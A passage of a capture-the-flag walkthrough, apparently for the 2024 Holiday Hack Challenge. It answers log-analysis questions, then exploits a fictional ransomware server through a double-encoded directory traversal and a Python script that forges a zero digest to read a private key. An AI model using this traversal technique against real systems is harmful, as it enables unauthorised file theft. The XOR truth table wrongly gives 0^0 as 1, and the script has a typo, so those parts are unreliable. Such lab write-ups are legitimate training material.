Using a command like such:

```bash
 grep 'WindowsEvent' log_chunk_*log | grep -v 'Pipeline' | grep -v 'CreatePipeInstance' | grep -v 'Pipe Connected' | grep -v 'Pipe Created' | grep -i pipe
```
{: data-commands="1" }

You could begin to see a pattern of a named pipes.  The string *after* the `\\pipe\\` is the answer.

```text
 grep 'WindowsEvent' log_chunk_*log | grep -v 'Pipeline' | grep -v 'CreatePipeInstance' | grep -v 'Pipe Connected' | grep -v 'Pipe Created' | grep -i pipe | cut -d '-' -f 7- | jq -c '. |{EventTime, Hostname, CommandLine} | select (.Hostname == "SleighRider.northpole.local")'
 <Truncated for Brevity>
 {"EventTime":"2024-09-15 10:38:22","Hostname":"SleighRider.northpole.local","CommandLine":"cmd.exe /c echo ddpvccdbr &gt; \\\\.\\pipe\\ddpvccdbr"}
 < Truncated for Brevity>
```
{: data-commands="1" }

Answer: `ddpvccdbr`

> Question 10: The attacker's process attempted to access a file. Submit the full and complete file path accessed by the attacker's process.

At this point, I'm assuming you're following along to get the answers just to flow through. Fair enough. I'm not extracting much value out of this challenge in order to communicate it's intention.  I took the Process ID, discovered in a previous question, and the hostname, and saved it to a file. then grepped through to look at some of the logs.

```bash
# Create File to Enumerate
grep 10014 log*.log | grep -i sleighrider > 10014.txt

# Log Entry of Interest
 cat 10014.txt| grep 'tmp' | cut -d '-' -f 7- | jq .
```
{: data-commands="2,5" }

Reverse engineering the thought process though, a [Sysmon eventID of 11](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90011) occured at 10:36:44 AM, on the file...

Answer: `C:\Users\elf_user02\Downloads\a9354673-3659-43e9-9842-2bde2c2e044a.tmp`

> Question 11: The attacker attempted to use a secure protocol to connect to a remote system. What is the hostname of the target server?

Look at the AuthLogs, there is only one hostname mentioned in all of the logs.

```bash
cat AuthLog.txt| cut -d '-' -f 7- | jq -r '.hostname' | sort | uniq
```
{: data-commands="1" }

Answer: `kringleSSleigH`

> Question 12: The attacker created an account to establish their persistence on the Linux host. What is the name of the new account created by the attacker?

Focusing again by `grep`ing the logs, only for case insensitive `kringlessleigh` and saving it to a file.  Enumerate the file, focusing on the `message` value.  There is some activity around a user being added to groups, and their user information changing. Looks fishy...

```text
cat kringlessleigh.txt| cut -d '-' -f 7- | jq -r '.message' | sort | uniq | grep -v 'logged out' | grep -v 'Failed' | grep -v 'Received disconnect' | grep -v 'Connection from'
Accepted key RSA SHA256:AbfXsQOO05qHNT98Rhe1B7KzURo0viFfq2/gpAWlP7E found at /home/kkringl315/.ssh/authorized_keys:1
Accepted publickey for kkringl315 from 34.30.110.62 port 41606 ssh2: RSA SHA256:AbfXsQOO05qHNT98Rhe1B7KzURo0viFfq2/gpAWlP7E
Accepted publickey for kkringl315 from 34.30.110.62 port 48202 ssh2: RSA SHA256:AbfXsQOO05qHNT98Rhe1B7KzURo0viFfq2/gpAWlP7E
Accepted publickey for kkringl315 from 34.30.110.62 port 58634 ssh2: RSA SHA256:AbfXsQOO05qHNT98Rhe1B7KzURo0viFfq2/gpAWlP7E
add 'ssdh' to group 'sudo'
add 'ssdh' to shadow group 'sudo'
changed user 'ssdh' information
<Truncated for brevity>
```
{: data-commands="1" }

Answer: `ssdh`

> Question 13: The attacker wanted to maintain persistence on the Linux host they gained access to and executed multiple binaries to achieve their goal. What was the full CLI syntax of the binary the attacker executed after they created the new user account?

We can modify our last command, this time looking at just the log message, since they appear to be logged sequentially.

```text
cat kringlessleigh.txt| cut -d '-' -f 7- | jq -r '.message'
<Truncated for Brevity>
 kkringl315 : TTY=pts/5 ; PWD=/opt ; USER=root ; COMMAND=/usr/sbin/adduser ssdh
pam_unix(sudo:session): session opened for user root(uid=0) by kkringl315(uid=1000)
group added to /etc/group: name=ssdh, GID=1002
group added to /etc/gshadow: name=ssdh
new group: name=ssdh, GID=1002
new user: name=ssdh, UID=1002, GID=1002, home=/home/ssdh, shell=/bin/bash, from=/dev/pts/6
pam_unix(passwd:chauthtok): password changed for ssdh
gkr-pam: couldn't update the login keyring password: no old password was entered
changed user 'ssdh' information
members of group users set by root to kkringl315,pmacct,ssdh
pam_unix(sudo:session): session closed for user root
 kkringl315 : TTY=pts/5 ; PWD=/opt ; USER=root ; COMMAND=/usr/sbin/usermod -a -G sudo ssdh
<Truncated for Brevity>
```
{: data-commands="1" }

Answer: `/usr/sbin/usermod -a -G sudo ssdh`

> Question 14: The attacker enumerated Active Directory using a well known tool to map our Active Directory domain over LDAP. Submit the full ISO8601 compliant timestamp when the first request of the data collection attack sequence was initially recorded against the domain controller.

<p>Look for LDAP authentication with an EventID of <a href="https://learn.microsoft.com/en-us/answers/questions/558208/ldap-ldaps-authentication-audit-through-win-events">2889</a>.  The query below could be adapted to <strong>ES|QL</strong> rather easily following the syntax used from previous answers.</p>

```text
 cat log*.log | grep 'WindowsEvent' | cut -d '-' -f 7- | jq -c '. | select (.EventID == 2889)| {Date}' | head -1
{"Date":"2024-09-16T11:10:12-04:00"}
```
{: data-commands="1" }

Answer: <code>2024-09-16T11:10:12-04:00`</code>

> Question 15: The attacker attempted to perform an ADCS ESC1 attack, but certificate services denied their certificate request. Submit the name of the software responsible for preventing this initial attack.

The terms to search for are within the question itself.

```text
 cat log*.log | grep -i 'certificate' | grep -i request | grep -i deni
<134>1 2024-09-16T11:14:12-04:00 dc01.northpole.local WindowsEvent - - - {"LogName": "Security", "Source": "Microsoft-Windows-Security-Auditing", "Date": "2024-09-16T11:14:12-04:00", "EventID": 4888, "Category": "Certification Services - Certificate Request Denied", "Level": "Information", "Keywords": "Audit Failure", "User": "N/A", "Computer": "dc01.northpole.local", "Description": "A certificate request was made for a certificate template, but the request was denied because it did not meet the criteria.", "UserInformation_UserName": "elf_user@northpole.local", "CertificateInformation_CertificateAuthority": "elf-dc01-SeaA", "CertificateInformation_RequestedTemplate": "Administrator", "ReasonForRejection": "KringleGuard EDR flagged the certificate request.", "AdditionalInformation_RequesterComputer": "10.12.25.24", "AdditionalInformation_RequestedUPN": "administrator@northpole.local"}
```
{: data-commands="1" }

If that's too verbose, extract the `ReasonForRejection`.

```text
cat log*.log | grep -i 'certificate request denied' | cut -d '-' -f 7- | jq '.ReasonForRejection'
"KringleGuard EDR flagged the certificate request."
```
{: data-commands="1" }

Answer: `Kringleguard`

> Question 16: We think the attacker successfully performed an ADCS ESC1 attack. Can you find the name of the user they successfully requested a certificate on behalf of?

Using the log syntax from the previous command, look for `Certification Services`, which will return the previous log, as well as the `Certificate Issuance` (second log entry).

```text
cat log*.log | grep -i 'Certification Services'
<Truncated for Brevity>
<134>1 2024-09-16T11:15:12-04:00 dc01.northpole.local WindowsEvent - - - {"LogName": "Security", "Source": "Microsoft-Windows-Security-Auditing", "Date": "2024-09-16T11:15:12-04:00", "EventID": 4886, "Category": "Certification Services - Certificate Issuance", "Level": "Information", "Keywords": "Audit Success", "User": "N/A", "Computer": "dc01.northpole.local", "Description": "A certificate was issued to a user.", "UserInformation_UserName": "elf_user@northpole.local", "UserInformation_UPN": "nutcrakr@northpole.local", "CertificateInformation_CertificateAuthority": "elf-dc01-SeaA", "CertificateInformation_CertificateTemplate": "ElfUsers", "AdditionalInformation_RequesterComputer": "10.12.25.24", "AdditionalInformation_CallerComputer": "172.24.25.153"}
< Truncated for Brevity>
```
{: data-commands="1" }

Extract the UPN, either manually, or using `jq`.

```text
cat log*.log | grep -i 'Certification Services' | cut -d '-' -f 7- | jq -r  '.UserInformation_UPN'
nutcrakr@northpole.local
```
{: data-commands="1" }

Answer: `nutcrakr`

> Question 17: One of our file shares was accessed by the attacker using the elevated user account (from the ADCS attack). Submit the folder name of the share they accessed.

Accessing a network share aligns with EventID 5140.  Look for the first entry pertaining to the `nutcrackr` user, with that EventID.  The Folder/Share Name is listed multiple times.

```text
cat log*.log | grep -i 'nutcrakr' | cut -d '-' -f 7- | jq -c '. | select ( .EventID == 5140)| {EventTime, Hostname, SubjectUserName, ObjectType, ShareName, ShareInformation_ShareName, ShareInformation_SharePath}'| head -1 | jq .
{
  "EventTime": "2024-09-16 11:18:43",
  "Hostname": "dc01.northpole.local",
  "SubjectUserName": "nutcrakr",
  "ObjectType": "File",
  "ShareName": "\\\\*\\WishLists",
  "ShareInformation_ShareName": "\\\\*\\WishLists",
  "ShareInformation_SharePath": "\\??\\C:\\WishLists"
}
```
{: data-commands="1" }

Answer: `WishLists`

> Question 18: The naughty attacker continued to use their privileged account to execute a PowerShell script to gain domain administrative privileges. What is the password for the account the attacker used in their attack payload?

Search for log files which indicate a `script` is being run. Then filter the results.

```text
cat log*.log | grep -i 'nutcrakr' | grep -i 'script' | cut -d '-' -f 7- | jq -r '. | select (.ScriptBlockText != null) | .ScriptBlockText'
Add-Type -AssemblyName System.DirectoryServices
$ldapConnString = "LDAP://CN=Domain Admins,CN=Users,DC=northpole,DC=local"
$username = "nutcrakr"
$pswd = 'fR0s3nF1@k3_s'
< Truncated for Brevity >
```
{: data-commands="1" }

Answer: `fR0s3nF1@k3_s`

> Question 19: The attacker then used remote desktop to remotely access one of our domain computers. What is the full ISO8601 compliant UTC EventTime when they established this connection?

Event IDs of 4624 with a LogonType of 10 indicate RDP connections.  Convert the time to be ISO8601 compliant.

```text
cat log*.log | grep -i 'EventID": 4624' | cut -d '-' -f 7- | jq -c '.| select (.LogonType == 10) | { WorkstationName, TargetUserName, TargetDomainName, EventTime, EventReceivedTime} '
{"WorkstationName":"DC01","TargetUserName":"nutcrakr","TargetDomainName":"NORTHPOLE","EventTime":"2024-09-16 11:35:57","EventReceivedTime":"2024-09-16T11:35:57-04:00"}
```
{: data-commands="1" }

Answer: `2024-09-16T15:35:57.000Z`

> Question 20: The attacker is trying to create their own naughty and nice list! What is the full file path they created using their remote desktop connection?

Knowing from a previous question the attempt to access the `WishList` share, we can assume to dig into logs with that value.  The very last entry has a mention of editing a file in notepad.

```text
cat log*.log | grep -i 'DC01' | grep -i 'wishlist' | cut -d '-' -f 7- | jq -r '.| select (.CommandLine != null)| .CommandLine'
"C:\Windows\system32\NOTEPAD.EXE" C:\WishLists\santadms_only\its_my_fakelst.txt
```
{: data-commands="1" }

Answer: `C:\WishLists\santadms_only\its_my_fakelst.txt`

> Question 21: The Wombley faction has user accounts in our environment. How many unique Wombley faction users sent an email message within the domain?

Look at the Mail Proxy logs, filter down to who sent an e-mail, and from the `northpole.local` domain. There were 4 accounts which had `wcub` in the name, aka a shortened version of Wombley Cube's full name.

```text
cat log*.log | grep -i 'SnowGlowMailPxy' | cut -d '-' -f 7- | jq -r '.From' | sort | uniq | grep 'northpole.local'
< Truncated for brevity> 
wcub101@northpole.local
wcub303@northpole.local
wcub808@northpole.local
wcube311@northpole.local
```
{: data-commands="1" }

Answer: `4`

> Question 22: The Alabaster faction also has some user accounts in our environment. How many emails were sent by the Alabaster users to the Wombley faction users?

Looking at the full list from the previous command, there were `asnowball` accounts as well. Use some `jq` filtering with Alabaster as the sender, and Wombley is the recipient.

```text
cat log*.log | grep -i 'SnowGlowMailPxy' | cut -d '-' -f 7- | jq -c '. | select (.To == "wcub101@northpole.local" or .To == "wcub303@northpole.local" or .To == "wcub808@northpole.local" or .To == "wcube311@northpole.local")' | jq '.From| select(contains("asnowball"))' | wc -l
22
```
{: data-commands="1" }

Answer: `22`

> Question 23: Of all the reindeer, there are only nine. What's the full domain for the one whose nose does glow and shine? To help you narrow your search, search the events in the 'SnowGlowMailPxy' event source.

```text
cat log*.log | grep -i 'SnowGlowMailPxy' | grep -i 'rudolph' | cut -d '-' -f 7- | jq -r '.From'
< Truncated for Brevity>
RudolphRunner@rud01ph.glow
```
{: data-commands="1" }

Answer: `rud01ph.glow`

> Question 24: With a fiery tail seen once in great years, what's the domain for the reindeer who flies without fears? To help you narrow your search, search the events in the 'SnowGlowMailPxy' event source.

Continuing with that logic, remove `rudolph` from the query, and extract all of the e-mail addresses of someone who sent an e-mail, and then extract the unique domain names.  Look for one of the reindeer names.

```text
cat log*.log | grep -i 'SnowGlowMailPxy' | cut -d '-' -f 7- | jq -r '.From' | sort | uniq | grep -v 'northpole.local' | cut -d '@' -f 2 | sort | uniq
bells.ring
blizzard.north
c0m3t.halleys
< Truncated for Brevity>
```
{: data-commands="1" }

Answer: `c0m3t.halleys`

### Objective Complete! {#objective-complete}

GLORRYYY! Both levels of ElfStack have been vanquished.  We learned how to use the Elastic Stack, or searching through log files using the command line when ELK failed to do it's job 😄.  Doing so helped us understand more about the Frostbit ransomware which spread across the network.  Hopefully this aids us in our future objectives.

### Objective Takeaways {#objective-takeaways-1}

<p>The ElfStack objective gave us some experience using <code>docker</code> compose, as well as with the ELK stack, and analyzing log files.  We used ES|QL, Elastic Queriers, and some command line kung fu to understand the activity of how the ransomware got a foothold and propogated on the network.</p>

## Objective: Decrypt the Naughty-Nice List {#objective-decrypt-the-naughty-nice-list}

> There are no silver level objectives for this objective, or the Deactivate objective which follows.  The intent being these are the penultimate and ultimate challenges of the CTF, and thereby intended to only be done once.

The objective states: **Decrypt the Frostbit-encrypted Naughty-Nice list and submit the first and last name of the child at number 440 in the Naughty-Nice list.**

### Download the Artifacts {#download-the-artifacts}

Talk to Tangle Coolbox on Wombley's side of the DMZ (right hand side of the game).  He's standing next to a Rasberry Pi.  Connect to it, read the introduction, scroll down and select **Generate &amp; Download Artifacts**.  Wait a few minutes for the ZIP file to generate and download.  This will generate a zip file- specific to your account to solve the Decrypt and Deactivate challenges.  As a result, you'll need to tailor the solution provided below to your specific artifacts.

### Hint from a Previous Objective {#hint-from-a-previous-objective}

While it's generating, let's briefly review a hint from some of the previous challenges which will be useful.  From the SantaVision Objective, it there was a message sent in the `frostbitfeed`.

![](/content/images/2024/12/image-22.png)

The message references a private key for a Let's Encrypt certificate, located at `/etc/nginx/certs/api.frostbit.api.key`.  This might be the private key we need to decrypt some information in the future. But for now, we'll make note of the absolute file path of the certificate.

Additionally, there's a note referencing a URI structure of `/api/v1/frostbitadmin/bot/<botuuid>/deactivate` and an invalid API Key:

![](/content/images/2024/12/image-24.png)

### ZIP File Contents {#zip-file-contents}

Unzip the file contents.  There are 5 files within the zipped folder.

<ul><li><code>frostbit_core_dump.13</code> - The file might have a different number appended to it, but its a memory dump of a system which had the ransomware installed.  We'll predominantly be analyzing this file.</li><li><code>ransomware_traffic.pcap</code> - a packet capture of the web traffic between the computer and the ransomware server.  It appears if the traffic is encrypted. Perhaps we can decrypt it to find some useful information. 🤔</li><li><code>naughty_nice_list.csv.frostbit</code> - the encrypted CSV file we need to decrypt, and find the 440th file.</li><li><code>frostbit.elf</code> - the binary file used to ransomware the system.  It will not in fact encrypt/ransomware your computer, but could be used in an alternative method to help solve the objective. However, not something leveraged to solve the challenge in this walkthrough.</li><li><code>DoNotAlterOrDeleteMe.frostbit.json</code> - a JSON file, which appears to include an array with the values of <code>digest</code>, <code>status</code>, and <code>statusid</code>.</li></ul>

We'll focus on the core dump for now.

### Enumerating the Core Dump {#enumerating-the-core-dump}

The `frostbit_core_dump` file can be analyzed using `strings`.  Firstly, I used a combination of `strings` and `less` to briefly look at the contents, and get a general feel of words and phrases to revist.  Additionally, I found it helpful to filer out strings shorter than 6 bytes (`-n 6`).

Below are some useful contents of the core dump, in no particular order.

#### TLS Secrets {#tls-secrets}

It appears to be the contents of an encryption log file.  Perhaps pertaining to the previously mentioned packet capture.

```text
strings frostbit_core_dump.13 | grep SECRET
CLIENT_HANDSHAKE_TRAFFIC_SECRET 68b2284713fe0581c691c9cece86fbdd0e29aa1a8649a5198a57d406188933d6 0930109d719a21251624325528f72a026dcbef0e9870dd0e13bb6f9b26f74b0b
SERVER_HANDSHAKE_TRAFFIC_SECRET 68b2284713fe0581c691c9cece86fbdd0e29aa1a8649a5198a57d406188933d6 d65b475125d14c9b4d3bb40ca06a94fd55c60d300c7b00a054316ea9babcd0a1
CLIENT_TRAFFIC_SECRET_0 68b2284713fe0581c691c9cece86fbdd0e29aa1a8649a5198a57d406188933d6 45def59e364afbbb04b042d6138583ded8731
0710674f204fb77192dcd94593c
SERVER_TRAFFIC_SECRET_0 68b2284713fe0581c691c9cece86fbdd0e29aa1a8649a5198a57d406188933d6 ca2b3841ff22a9b482a9b29588d2817b26a0f
7eb66b31d5cd3cdb21f407ca6fd
```
{: data-commands="1" }

#### References to Website {#references-to-website}

Grepping for `https` or `frostbit.app` (taken from the key name found in the MQTT message), shows a few possible websites to visit.

```text
strings frostbit_core_dump.13 | grep https
https://api.frostbit.app/view/S4Sv50fsfPwIyQ/e542cd81-fa30-4d32-8603-7a15a7003b89/status?digest=00a20002944040a9440605310a060533
https://api.frostbit.app/view/S4Sv50fsfPwIyQ/e542cd81-fa30-4d32-8603-7a15a7003b89/status?digest=00a20002944040a9440605310a060533
https://api.frostbit.app/api/v1/bot/e542cd81-fa30-4d32-8603-7a15a7003b89/session
https://api.frostbit.app/api/v1/bot/e542cd81-fa30-4d32-8603-7a15a7003b89/keyit
```
{: data-commands="1" }

Since we're dealing with websites, be sure to turn on your favorite proxy (Burp/ZAP) before you proceed and route all web traffic for the `frostbit.app` website through.  We'll need it for later portions of both challenges, so it helps for documentation purposes to have it on from the very beginning.

The `/keyit` URI doesn't appear to be immediately useful.  However, visiting the `/session` URI returns a nonce value.  Lastly, visiting the `/status` URI with the necessary `digest` parameter value, returns a ransomware note!

![](/content/images/2024/12/image-23.png)

There's a countdown, and a note explaining Wombley's evil intentions.

### Enumerating the Ransomware Note {#enumerating-the-ransomware-note}

#### Source Code `debugData` Reference {#source-code-debugdata-reference}

We can dig further into the ransomware note, by inspecting the page source of `/status`.  The very beginning of the javascript mentions a "debug" functionality.

```javascript
   <script>
        // Default values with placeholders for data passed from the server-side Python script
        const isExpired = false;
        const expiryTime = 1734998400;
        const uuid = "f15b11de-c727-4d70-b68c-d300b37e0150";
        const debugData = false;
        const deactivated = false;
        const decryptedkey = false;

        // Decode base64 debug data if it's not "false"
        let decodedDebugData = null;
        if (debugData) {
            try {
                decodedDebugData = atob(debugData);
            } catch (e) {
                console.error('Error decoding debug data: ', e, debugData);
                decodedDebugData = "Error decoding debug data. " + e + " " + debugData;
            }
        }
```

Additionally, there was a hint referencing that the ransomware had "dev mode" still enabled.  Since the javascript includes an if statement to check if `debugData=true`, attempt to pass a paramater to the website to trigger dev mode.  It may take a few attempts, but the correct parameter/value is `debug=true`(or `debug=1`).  Be sure to append it to the original URL with an `&debug=true`.  Doing so, will return a slightly larger web page, with a **Debug Data** header, and debug data:

```json
{"uuid": "f15b11de-c727-4d70-b68c-d300b37e0150", "nonce": "REDACTED", "encryptedkey": "REDACTED", "deactivated": false,  "etime": 1734998400}
```

#### Website Syntax {#website-syntax}

Assessing the entire URI of the ransomware note: `/view/tKkASjlN72EUkPZJiCHZ/f15b11de-c727-4d70-b68c-d300b37e0150/status?digest=1808549020d08084000050000361100c`, the values look like some of the information in the `DoNotAlterOrDeleteMe.frostbit.json` file (`digest`, and `statusid`.).  Additionally, grepping for this value `f15b11de-c727-4d70-b68c-d300b37e0150` in the URI, returns references to `RID`, as well as follow the API endpoint syntax `/api/v1/bot` which we saw previously in the SantaVision note, which called it the `botuuid`.  The debug data also included a `uuid` parameter.

Putting it all together, it appears the ransomware URL is: `https://api.frostbit.app/view/<statusID>/<botUUID>/status?digest=<digestvalue>`.  We can infer the `botUUID` is a unique identifier to our network which has been encrypted

#### Three Important Error Messages {#three-important-error-messages}

Sing with ME! "*On the third day of Holiday Hack Challenge, the ransomware website gave to me, Three important error messages!!!!!*"

Yeah, not well known... but maybe one day.  Poor jokes aside, now that we have a debugging capability we can poke at the website a bit more to see if we can elicit any weird responses from the web server.

Going back to the URL structure - `https://api.frostbit.app/view/<statusID>/<botUUID>/status?digest=<digestvalue>` - we as the user can control (i.e. change) all of those values to alter the response from the server.  We'll avoid playing with the UUID value, given our previous assumptions.  This leave to play around with the `digestvalue` and the `statusID`.  Manually fuzzing those parameter values yields three separate error messages, which both provide insight into the web application functionality, and further enumeration steps.

##### Error Message #1 - Library Reference &amp; Parameter Link {#error-message-1library-reference-parameter-link}

Firstly, by appending any alpha-numeric character to the digest value - such as changing `digest=1808549020d08084000050000361100c` to `digest=1808549020d08084000050000361100cd` - yields this error:

```json
{"debug":true,"error":"Status Id File Digest Validation Error: Traceback (most recent call last):\n  File \"/app/frostbit/ransomware/static/FrostBiteHashlib.py\", line 55, in validate\n    decoded_bytes = binascii.unhexlify(hex_string)\nbinascii.Error: Odd-length string\n"}
```

This error message provides 2 important bits of insight:

<ol><li>The digest value is dependent upon the value of the Status ID</li><li>The server is using a library called <code>FrostBiteHashlib.py</code> located in the <code>/app/frostbit/ransomware/static</code> directory.</li></ol>

Fuzzing the digest value by replacing a character with a non-hexidecimal value (i.e. `digest=1808549020d08084000050000361100z`) would also yield an error message referencing the library, as well.  However, it would not indicate the connection between the digest and status ID.

Navigating to [https://api.frostbit.app/static/FrostBiteHashlib.py](https://api.frostbit.app/static/FrostBiteHashlib.py) will download a file! We'll analyze that file in a bit.

##### Error Message #2 - Status ID Abstract File Reference {#error-message-2status-id-abstract-file-reference}

Fuzzing the `statusID` and adding/replacing any alpha-numeric character yields the following error message:

```json
{"debug":true,"error":"Status Id File Not Found"}
```

This message indicates that the statusID is in fact an obfuscated reference to a file - presumably located on the server. An important insight, which would allow us to enumerate for a possible local file inclusion vulnerability within the application.  However, we would need to enumerate further to validate that assumption.

##### Error Message #3 - Invalid Status ID or Digest {#error-message-3invalid-status-id-or-digest}

Now that we know the correlation between `statusID` and a local file, attempting to fuzz the `statusID` with a directory traversal value, such as `../../../../../etc/passwd` will yield varying results, depending upon how the data is encoded prior to sending to the server.  Encoding the special characters once, will yield a `HTTP 400 Bad Request` error, indicating an nginx server - possibly a reverse proxy.  <a href="https://cyberchef.io/#recipe=URL_Encode(true)URL_Encode(true)&amp;input=Li4vLi4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA">Double encoding</a> the value, however, yields yet another error message:

```json
{"debug":true,"error:"Invalid Status Id or Digest"}
```

Since the error message has changed from `File Not Found` to an `Invalid Status ID or Digest` we can assume the server is Linux based, and directory traversal is possible with a double encoded directory traversal.  We can further validate these assumptions by looking for a file that is extremely unlikely to exist on the system, such as `/etc/zentester`, and the previous `File Not Found` error returns.

One other important bit of information to extract is the minimum number of directories which need to be escaped in order to get to the root directory, `/`.  This can be done by reducing the number of directory escapes (`../)` - as  `%252E%252E%252F` literals - included in the `StatusID`.  Doing so, we will find that we need a minimum of 4 directory escapes to reach the root directory.

But to summarize to this point, we've found a way to enumerate local files on the server.  If only there were a way to possibly calculate that digest hash value...

#### FrostbiteHashlib.py {#frostbitehashlibpy}

Taking a detour from analyzing the error messages - let's revisit the FrostbiteHashlib.py file.  Specifically lines 14 - 31, with the `compute_hash` function.  Below is the code with comments added:

```python
    def _compute_hash(self) -> bytes:
        hash_result = bytearray(self.hash_length)
        count = 0

        # Process file bytes
        for i in range(len(self.file_bytes)):
            # for each byte, the byte is xor'd with a nonce_byte
            xrd = self.file_bytes[i] ^ self.nonce_bytes[i % self.nonce_bytes_length]
            # result is then xor'd again with the current value in hash_result
            hash_result[count % self.hash_length] = hash_result[count % self.hash_length] ^ xrd
            count += 1

        # Process filename bytes
        garbled = ""
        for i in range(len(self.filename_bytes)):
            
            # keep count stays within bounds of hash_result
            count_mod = count % self.hash_length
            # and keep count cyclically over the filename_bytes
            count_filename_mod = count % self.filename_bytes_length
            # and count is used cyclically over nonce_bytes
            count_nonce_mod = count % self.nonce_bytes_length
            # current byte from filename bytes is XOR'd with current byte from nonce_bytes
            garbled += (chr(self.filename_bytes[count_filename_mod]))
            xrd = self.filename_bytes[count_filename_mod] ^ self.nonce_bytes[count_nonce_mod]
            # result of XOR is combined with bitwise &
            hash_result[count_mod] = hash_result[count_mod] & xrd
            count += 1
```
{: file="frostbitehashlib.py" }

It appears to create a hash based on iterating through the file contents, and then the filename.  For both, it computes an [XOR](https://en.wikipedia.org/wiki/Exclusive_or#Bitwise_operation) and then a bitwise [AND](https://en.wikipedia.org/wiki/Bitwise_operation#AND) operation between the file contents/name and the nonce.

##### Side Quest in Maths {#side-quest-in-maths}

For those unfamiliar, who didn't click on the previous XOR and AND operator links, a brief review on the math functions.

The result in each position is 1 if only one of the bits is 1, but will be 0 if both are 0 or both are 1.  For visual learners - bitwise XOR function in binary ( `[First Value] ^ [Second Value] = [Result]`)

<table>
<thead>
<tr>
<th>First Value</th>
<th>Second Value</th>
<th>Result</th>
</tr>
</thead>
<tbody>
<tr>
<td>1</td>
<td>1</td>
<td>0</td>
</tr>
<tr>
<td>1</td>
<td>0</td>
<td>1</td>
</tr>
<tr>
<td>0</td>
<td>1</td>
<td>1</td>
</tr>
<tr>
<td>0</td>
<td>0</td>
<td>1</td>
</tr>
</tbody>
</table>

In regards to bitwise AND Operations - if both values are 1, then the result is 1, otherwise the result is 0.  Again, displayed in a graph (`[First Value] & [Second Value] = [Result]`):

<table>
<thead>
<tr>
<th>First Value</th>
<th>Second Value</th>
<th>Result</th>
</tr>
</thead>
<tbody>
<tr>
<td>1</td>
<td>1</td>
<td>1</td>
</tr>
<tr>
<td>1</td>
<td>0</td>
<td>0</td>
</tr>
<tr>
<td>0</td>
<td>1</td>
<td>0</td>
</tr>
<tr>
<td>0</td>
<td>0</td>
<td>0</td>
</tr>
</tbody>
</table>

#### Connecting the Dots... {#connecting-the-dots}

We have a user controlled input value, `statusID`, which can be used to retrieve local files on the server, if the parameter value passed with `digest` is set appropriately.  We know the value uses the `FrostBiteHashlib.py` given the previous error messages.  We also know the hash value is generated by performing an XOR of the file contents/filename and the nonce value, and then an AND operator of that result and the existing hash value.  It repeats over the 16 bytes of the hash, for the entirety of the file contents, and then the filename.

Therefore, using the hint from the SantaVision objective, a particular file of interest is the `/etc/nginx/certs/api.frostbit.api.key`. This perhaps might be the private key needed to decrypt the naught nice list.  Since we are unsure of the size of the file, we would need to gerate a hash value that is `00000000000000000000000000000000`, by passing in the appropriate filename.  We know the filename must contain at least 4 directory traversals, and the full path to the key, `/etc/nginx/certs/api.frostbit.api.key`.

The easiest way to achieve a zero `digest` value would be to include the nonce value in the file path, and in the appropriate location, so it will perform a `1^1=0` XOR operation, which will guarantee a 0 after the AND operation.  Additionally, from fuzzing the status ID, we can assume URI is being processed by a reverse proxy (also mentioned in one of the hints), which will require being extra careful in crafting our payload.

### Scripting a File Path {#scripting-a-file-path}

Since we've connected the dots, we should be able to use the library we have downloaded locally, to test our path provided.  The goal of the script will be:

<ul><li>Provide a file path in the script which has a minimum of 5 directory escapes, and the absolute path of the private key.</li><li>We need a minimum of 5 directory escapes, from the minimum of 4 needed to get to the root directory, plus 1  more, as we will also include the <code>nonce</code> value two times in the file path.</li><li>The nonce is repeated twice, since the nonce value is only 8 bytes long, but the hash value is 16 bytes long.  Therefore, by having the nonce value equal itself for a full 16 bytes will guarantee a 0 digest value for all future iterations of the AND operation of the hash and the XOR result.</li><li>Given the need to double encode the statusID to return the error message of the file existing on the system, we can assume the server is using a reverse proxy to process the user input.  We will URL encode the nonce value once, while the full directory traversal will be double encoded.</li><li>Another constraint identified during testing was if the length of the status ID input into the URL was 245 characters or longer, a <code>statusID Too Long</code> error would return.</li></ul>

Now that we have all the constraints, we can develop a function to test the creation of the digest hash.  The goal of the function is to manually test various filename lengths which would still appropriately navigate to the `api.frostbit.app.key` file, while also placing the the twice repeated nonce in the proper location to match with the server's provided nonce value, triggering a generation of a `00` digest value for 16 bytes.

The placement of our 2x nonce can be adjusted using two main values:

<ol><li>An additional directory escape, i.e. more than the originally determined 5 - to move the nonce 3 bytes</li><li>A single byte value by providing a individual character, before the nonce.  Alternatively, a forward slash could be used, repeated within a directory escape.  I actually found the need for using both.</li></ol>

From here, I've found by testing a few times with different nonces, and in talking with others who completed the challenge, that the payload will vary and be 100% dependent on your generated content.

For testing purposes, I found it helpful to print the bytes which were being XOR'd during the `compute_hash` function. This could be entered in between the `count_nonce_mod` and `xrd` variable declarations, like so:

```python
< -- Previous lines of _compute_hash function truncated for brevity -->
            count_nonce_mod = count % self.nonce_bytes_length
            # current byte from filename bytes is XOR'd with current byte from nonce_bytes
            print(f"Comparing {chr(self.filename_bytes[count_filename_mod])} to {chr(self.nonce_bytes[count_nonce_mod])}")
            xrd = self.filename_bytes[count_filename_mod] ^ self.nonce_bytes[count_nonce_mod]
< -- truncated for brevity -->
```

The `test_frostbyte128()` function is below.  I just added the function within the original `FrostBiteHashlib.py` file, and called the function after creation.

The function sets up a "dummy file" of a random filesize.  The `file_length` can be manually adjusted after validating a `0` digest value, to ensure that a different file size didn't impact the hashing of the filename.  I manually added my specific nonce value as well.

The `filename_bytes` was the payload of the directory traversal, including the nonce.  I double encode the payload, to ensure the payload length would be short enough to be processed by the server.

Lastly, the `Frostbyte128` class is instantiated with my variables, and the hash is calculated and saved within `hex_result`.  Then all of the important values are printed - the `hex_result` to ensure the digest value will return a `0` digest, the unencoded directory traversal, and the double encoded payload, which can be passed into the URL.  Below is the code, including my final payload after many rounds of trial and error.

```python
# Define a test function
def test_frostbyte128():

    # Setup Dummy File
    file_length = 3209
    file_bytes = b"c" * file_length4
    nonce_bytes = binascii.unhexlify("510f1ccb54b9cbc7")

    # create filename string and eventual payload
    filename_bytes = b"AAAA"  + nonce_bytes*2 + b"/../../../////../../" + b"etc/nginx/certs/api.frostbit.app.key"
    double_encoded = urllib.parse.quote(urllib.parse.quote(filename_bytes, safe="").replace(".","%2E"), safe="")
    
    if (len(double_encoded) > 244):
        print("[ ERROR ] - Payload too large! Will not be processed by server.")
    
    frostbyte = Frostbyte128(file_bytes, filename_bytes, nonce_bytes)
    hex_result = frostbyte.hexdigest()
    print(f"Hex Digest: {hex_result}")
    print(f"Original : {filename_bytes}")
